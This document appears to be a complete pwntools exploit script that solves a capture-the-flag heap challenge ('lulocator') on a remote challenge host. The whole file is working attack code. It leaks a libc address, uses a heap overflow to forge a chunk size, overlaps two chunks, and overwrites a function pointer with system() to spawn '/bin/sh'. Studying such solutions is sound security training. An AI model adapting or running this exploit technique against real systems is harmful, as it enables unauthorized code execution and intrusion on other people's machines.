from pwn import *

# Setup
elf = context.binary = ELF('./lulocator_patched')
libc = ELF('./libc.so.6') 

# p = process('./lulocator_patched')
p = remote('chall.ehax.in', 40137)
# gdb.attach(p, 'continue') # Uncomment to debug
context.log_level = 'info'

def new(size):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'size: ', str(size).encode())
    p.recvuntil(b'index=')
    return int(p.recvline().strip())

def write_chunk(idx, length, data):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'idx: ', str(idx).encode())
    p.sendlineafter(b'len: ', str(length).encode())
    p.sendafter(b'data: ', data)

def delete(idx):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'idx: ', str(idx).encode())

def info(idx):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'idx: ', str(idx).encode())
    p.recvuntil(b'out=')
    out_leak = int(p.recvuntil(b' ', drop=True), 16)
    return out_leak

def set_runner(idx):
    p.sendlineafter(b'> ', b'5')
    p.sendlineafter(b'idx: ', str(idx).encode())

def run():
    p.sendlineafter(b'> ', b'6')

# 1. Allocate 3 adjacent chunks
log.info("Allocating Chunks 0, 1, and 2...")
idx0 = new(0x18)
idx1 = new(0x18)
idx2 = new(0x18)

# 2. Leak Libc via info
stdout_leak = info(idx0)
libc.address = stdout_leak - libc.sym['_IO_2_1_stdout_']
log.success(f"Libc base: {hex(libc.address)}")
system_addr = libc.sym['system']

# 3. Overflow Chunk 0 to corrupt Chunk 1's size
# Chunk 0 data buffer is exactly 32 bytes away from Chunk 1's header
log.info("Overwriting Chunk 1's size to 0xA1...")
payload_size = b"A" * 32 + p64(0xa1)
write_chunk(idx0, len(payload_size), payload_size)

# 4. Free Chunk 1. It goes into the free list with the forged size of 0xA0.
log.info("Freeing corrupted Chunk 1...")
delete(idx1)

# 5. Allocate Chunk 3 with size 0x68. 
# The allocator aligns 0x68+0x28 to 0xA0, taking our corrupted chunk from the free list.
# Chunk 3 will now physically overlap with Chunk 2.
log.info("Allocating Chunk 3 to overlap with Chunk 2...")
idx3 = new(0x68)

# 6. Write to Chunk 3 to overwrite Chunk 2's runner and data
# Offset from Chunk 3's data to Chunk 2's runner is 56 bytes.
# Offset from Chunk 3's data to Chunk 2's data buffer is 80 bytes.
payload_runner = b"A" * 56
payload_runner += p64(system_addr)
payload_runner = payload_runner.ljust(80, b"B")
payload_runner += b"/bin/sh\x00"

log.info("Overwriting Chunk 2's runner and injecting /bin/sh...")
write_chunk(idx3, len(payload_runner), payload_runner)

# 7. Trigger the shell!
log.info("Triggering system('/bin/sh')!")
set_runner(idx2)
run()

p.interactive()